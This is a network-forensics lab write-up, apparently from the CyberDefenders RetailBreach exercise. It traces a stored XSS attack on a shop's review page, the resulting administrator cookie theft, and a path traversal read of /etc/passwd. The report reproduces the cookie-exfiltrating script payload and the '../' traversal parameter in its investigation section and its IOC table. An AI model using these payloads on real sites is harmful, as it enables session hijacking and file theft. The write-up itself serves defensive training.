# Incident Report: ShopSphere Retail Breach (Stored XSS to Session Hijack)

**Platform:** CyberDefenders, RetailBreach lab (Network Forensics)  
**Tools:** Wireshark, CyberChef  
**Analyst:** Avneet Singh  

## 1. Executive Summary

A packet capture was analysed after unusual late-night administrator logins on the ShopSphere online store. The attacker at `111.224.180.128` mapped the site with a directory brute-forcing tool, injected a stored cross-site scripting (XSS) payload into the product reviews page, and stole the administrator's session cookie when the administrator viewed that page. The attacker then used the stolen session to reach `log_viewer.php` and exploited a path traversal flaw to read `/etc/passwd`.

**Verdict:** True Positive  
**Severity:** Critical. The attacker took over an administrator session and could read files outside the web root.

## 2. Scope and Environment

| Item | Value |
|---|---|
| Evidence | `RetailBreach.pcap` |
| Web server | `73.124.17.52` |
| Attacker | `111.224.180.128` |
| Administrator | `135.143.142.5` |

The roles were identified from HTTP traffic. The server answered the requests, the attacker sent the suspicious ones, and the third address was the administrator browsing the site.

## 3. Investigation

### 3.1 Identifying the attacker
The Endpoints statistics showed three IP addresses. Most traffic was between `73.124.17.52` and `111.224.180.128`, and HTTP traffic showed the first was the web server. The remaining one was therefore the attacker.

![Endpoints in Wireshark](Screenshots/retail1.png)

### 3.2 Directory brute-forcing
Filtering with `ip.src==111.224.180.128 and http` showed many requests with the User-Agent `gobuster`. This is the default User-Agent of the Gobuster directory brute-forcing tool, so the attacker was automatically guessing hidden paths.

### 3.3 Stored XSS
Filtering with `ip.src==111.224.180.128 and http contains "script"` showed mostly GET requests and one POST to `/reviews.php` (frame 10060). The body was URL-encoded. Decoded with CyberChef, it read:

```html
<script>fetch('http://111.224.180.128/' + document.cookie);</script>
```

Anyone who views the page runs this script, which sends their session cookie to the attacker's machine.

![XSS payload in the POST request](Screenshots/retail2.png)

### 3.4 Administrator visits the poisoned page
Filtering with `ip.src!=111.224.180.128 and http contains "reviews.php"` showed two administrator requests: frame 61 (before the injection) and frame 10106 (after it). The second was the one that triggered the payload, at **29-03-2024 12:09:50 UTC**.

![Administrator request and arrival time](Screenshots/retail3.png)

### 3.5 Session token theft
Following the HTTP stream of frame 10106 shows the administrator's session cookie. The stolen token was:

```
lqkctf24s9h9lg67teu8uevn3q
```

### 3.6 Path traversal in `log_viewer.php`
Filtering with `ip.src==111.224.180.128 and http and frame.number > 10106` showed the attacker's later requests. The last three went to `log_viewer.php`, and the final one used this parameter:

```
file=../../../../../etc/passwd
```

Following its HTTP stream confirmed that the script returned the file, so `log_viewer.php` does not validate the `file` parameter.

![Path traversal request and response](Screenshots/retail4.png)

## 4. Timeline (UTC, 29 March 2024)

| Event | Evidence |
|---|---|
| Directory brute-forcing with Gobuster | Frames from `111.224.180.128`, User-Agent `gobuster` |
| Administrator views `/reviews.php` (before injection) | Frame 61 |
| XSS payload posted to `/reviews.php` | Frame 10060 |
| Administrator views the poisoned page, cookie sent to attacker | Frame 10106, 12:09:50 |
| Attacker uses the stolen session on `log_viewer.php` | Requests after frame 10106 |
| Path traversal reads `/etc/passwd` | Last attacker request |

## 5. Indicators of Compromise

| Type | Value | Context |
|---|---|---|
| IP | `111.224.180.128` | Attacker, also receives the stolen cookie |
| User-Agent | `gobuster` | Directory brute-forcing tool |
| Payload | `<script>fetch('http://111.224.180.128/' + document.cookie);</script>` | Stored XSS in `/reviews.php` |
| Session token | `lqkctf24s9h9lg67teu8uevn3q` | Stolen administrator session |
| URL parameter | `file=../../../../../etc/passwd` | Path traversal on `log_viewer.php` |

## 6. MITRE ATT&CK Mapping

| Technique | Evidence |
|---|---|
| T1595.003 Active Scanning: Wordlist Scanning | Gobuster brute-forcing |
| T1190 Exploit Public-Facing Application | Stored XSS and path traversal |
| T1539 Steal Web Session Cookie | Script sending `document.cookie` to the attacker |
| T1550.004 Use Alternate Authentication Material: Web Session Cookie | Attacker reusing the administrator's session |
| T1005 Data from Local System | Reading `/etc/passwd` |

## 7. Recommendations

- **Contain:** Invalidate all active administrator sessions, remove the malicious review, block `111.224.180.128`, and review what the attacker accessed with the stolen session.
- **Fix:** Sanitise and encode user input on the reviews page, validate the `file` parameter in `log_viewer.php` against an allowlist, and set the `HttpOnly` and `Secure` flags on session cookies.
- **Harden:** Add a Content Security Policy, bind sessions to additional factors such as client details, and require MFA for administrators.
- **Detect:** Alert on known scanner User-Agents, bursts of 404 responses from one IP, `<script>` in POST bodies, `../` sequences in parameters, and administrator logins outside working hours.

## 8. What I Learned

This lab showed how a single stored XSS flaw can lead to administrator account takeover, and how a second flaw in an admin-only page then exposes system files. I practised separating the roles of server, attacker and administrator in a capture using endpoints and HTTP traffic, decoding payloads in CyberChef, and following a session from the injection to the stolen cookie. It also showed me why cookie flags such as `HttpOnly` and input validation matter.
